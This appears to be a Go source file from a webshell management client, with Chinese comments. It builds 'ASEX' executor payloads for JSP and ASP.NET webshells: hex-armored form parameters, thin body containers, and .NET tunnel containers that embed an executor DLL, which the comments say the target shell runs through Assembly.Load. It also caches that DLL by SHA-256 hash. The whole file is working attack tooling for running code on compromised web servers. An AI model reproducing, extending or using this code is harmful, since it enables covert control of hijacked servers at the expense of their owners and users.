package jpsexec

import (
	"crypto/sha256"
	"encoding/base64"
	"encoding/binary"
	"encoding/hex"
	"fmt"
)

// IsMode 判断 JSP 卡片是否走执行器池。
// 旧 JSP 静态模式（EVAL/Base64/Base58/ROT13/XOR/HEX/ASCII）已下线：
// JSP/JSPX 的所有调用点一律产出 ASEX 载荷，不再触发任何编译。
func IsMode(string) bool { return true }

const hexDigits = "0123456789abcdef"

// Armor 返回 "01"+lowercase hex。前导 0x01 保证 BigInteger 解码不吃前导零。
// 仅表单传输（Exec 的 e/p、.NET 的 e/p）使用；body/隧道协议用 BodyPayload 薄容器。
func Armor(b []byte) string {
	out := make([]byte, 2+len(b)*2)
	out[0], out[1] = '0', '1'
	for i, v := range b {
		out[2+i*2] = hexDigits[v>>4]
		out[3+i*2] = hexDigits[v&0x0f]
	}
	return string(out)
}

// IsDotNetMode 判断 .NET 卡片是否走执行器池。
// 旧 .NET 静态模式（EVAL/Base64/...）已下线：ASPX/ASHX/ASMX 一律产出 ASEX。
func IsDotNetMode(string) bool { return true }

// EncodeRequest 生成直连模式的表单请求体：e=引擎类、p=ASEX 载荷。
func EncodeRequest(payload string) string {
	return "e=" + Armor(EngineClass()) + "&p=" + Armor([]byte(payload))
}

// BodyPayload 把完整 ASEX 容器（Call 的产出）转成"薄容器"：
//
//	u32 clsLen | cls | u16 nArgs | (u32 argLen | arg)*
//
// 参数一律 UTF-8（壳按 UTF-8 解码成正确字符，目标 JVM 落盘时自行按系统编码处理）。
// 不再随请求携带 3.2KB 引擎类、32 字节哈希，也不做 hex 装甲。
func BodyPayload(payload string) ([]byte, error) {
	b := []byte(payload)
	// "ASEX" + ver + flags + sha256(32) + u32 clsLen
	if len(b) < 6+32+4 || string(b[:4]) != "ASEX" || b[4] != 1 {
		return nil, fmt.Errorf("jpsexec: 非 ASEX v1 载荷")
	}
	o := 6 + 32
	cl := int(binary.BigEndian.Uint32(b[o:]))
	o += 4
	if cl <= 0 || o+cl+2 > len(b) {
		return nil, fmt.Errorf("jpsexec: 载荷类长度非法")
	}
	out := make([]byte, 0, len(b)-38)
	var u32 [4]byte
	binary.BigEndian.PutUint32(u32[:], uint32(cl))
	out = append(out, u32[:]...)
	out = append(out, b[o:o+cl]...)
	o += cl
	n := int(binary.BigEndian.Uint16(b[o:]))
	o += 2
	var u16 [2]byte
	binary.BigEndian.PutUint16(u16[:], uint16(n))
	out = append(out, u16[:]...)
	for i := 0; i < n; i++ {
		if o+4 > len(b) {
			return nil, fmt.Errorf("jpsexec: 参数长度截断")
		}
		ln := int(binary.BigEndian.Uint32(b[o:]))
		o += 4
		if ln < 0 || o+ln > len(b) {
			return nil, fmt.Errorf("jpsexec: 参数截断")
		}
		binary.BigEndian.PutUint32(u32[:], uint32(ln))
		out = append(out, u32[:]...)
		out = append(out, b[o:o+ln]...)
		o += ln
	}
	if o != len(b) {
		return nil, fmt.Errorf("jpsexec: 载荷尾部有多余字节")
	}
	return out, nil
}

// SlimDotNetPayload 把 CallDotNet 产出的 ASEX 瘦身：原始载荷里内嵌了整份
// DLL 作 cls（24KB），而目标端 Ae.Run 只按长度跳过 cls、并不使用它。
// 瘦身后 cls 为空、哈希为空串哈希，参数区逐字节保留；Ae 的解析偏移不变。
func SlimDotNetPayload(payload string) (string, error) {
	b := []byte(payload)
	if len(b) < 6+32+4 || string(b[:4]) != "ASEX" || b[4] != 1 {
		return "", fmt.Errorf("jpsexec: 非 ASEX v1 载荷")
	}
	o := 6 + 32
	cl := int(binary.BigEndian.Uint32(b[o:]))
	o += 4
	if cl < 0 || o+cl+2 > len(b) {
		return "", fmt.Errorf("jpsexec: 载荷类长度非法")
	}
	// 参数区：u16 nArgs + (u32 argLen | arg)*，必须精确消费到结尾。
	p := o + cl
	n := int(binary.BigEndian.Uint16(b[p:]))
	p += 2
	for i := 0; i < n; i++ {
		if p+4 > len(b) {
			return "", fmt.Errorf("jpsexec: 参数长度截断")
		}
		ln := int(binary.BigEndian.Uint32(b[p:]))
		p += 4
		if ln < 0 || p+ln > len(b) {
			return "", fmt.Errorf("jpsexec: 参数截断")
		}
		p += ln
	}
	if p != len(b) {
		return "", fmt.Errorf("jpsexec: 载荷尾部有多余字节")
	}
	h := sha256.Sum256(nil)
	out := make([]byte, 0, 6+32+4+(len(b)-(o+cl)))
	out = append(out, 'A', 'S', 'E', 'X', 1, b[5])
	out = append(out, h[:]...)
	var u32 [4]byte
	binary.BigEndian.PutUint32(u32[:], 0)
	out = append(out, u32[:]...)
	out = append(out, b[o+cl:]...)
	return string(out), nil
}

// BodyContainerNet 生成 .NET 无参 body 容器并 base64 编码：
// base64(ASEX|u32 dllLen|dll|hex(slim ASEX))。壳端整段读 body 解 base64 后
// Assembly.Load 并交给 Ae，与隧道协议共用同一容器格式，只是不加密、不带 e/p 参数。
func BodyContainerNet(payload string) (string, error) {
	slim, err := SlimDotNetPayload(payload)
	if err != nil {
		return "", err
	}
	return base64.StdEncoding.EncodeToString(TunnelPayloadNet(slim)), nil
}

// NeedDLLMarker 是无参 body 壳在“缓存未命中”时返回的哨兵串：
// 客户端看到它就知道要补发全量容器（AppDomain 回收后静态缓存会丢）。
const NeedDLLMarker = "ASPARTAME_NEED_DLL"

// DLLHashHex 返回预编译执行器 DLL 的 SHA-256 小写 hex（壳端缓存键）。
func DLLHashHex() string {
	h := sha256.Sum256(DLLClass())
	return hex.EncodeToString(h[:])
}

// CachedBodyNet 生成 .NET 无参 body 的缓存令牌并 base64 编码：
// base64('C' | dllHashHex(64) | hex(slim ASEX))。壳端程序集已按哈希缓存时
// 只需这段令牌（通常 ~250 字符），代替每次重发 24KB DLL + Assembly.Load。
func CachedBodyNet(payload string) (string, error) {
	slim, err := SlimDotNetPayload(payload)
	if err != nil {
		return "", err
	}
	material := make([]byte, 0, 1+64+len(slim)*2+2)
	material = append(material, 'C')
	material = append(material, DLLHashHex()...)
	material = append(material, Armor([]byte(slim))...)
	return base64.StdEncoding.EncodeToString(material), nil
}

// TunnelPayloadNet 生成 .NET 隧道容器：ASEX|u32 dllLen|dll|hex(payload)。
func TunnelPayloadNet(payload string) []byte {
	dll := DLLClass()
	out := make([]byte, 0, 8+len(dll)+2+len(payload)*2)
	out = append(out, 'A', 'S', 'E', 'X')
	out = append(out, byte(len(dll)>>24), byte(len(dll)>>16), byte(len(dll)>>8), byte(len(dll)))
	out = append(out, dll...)
	out = append(out, Armor([]byte(payload))...)
	return out
}
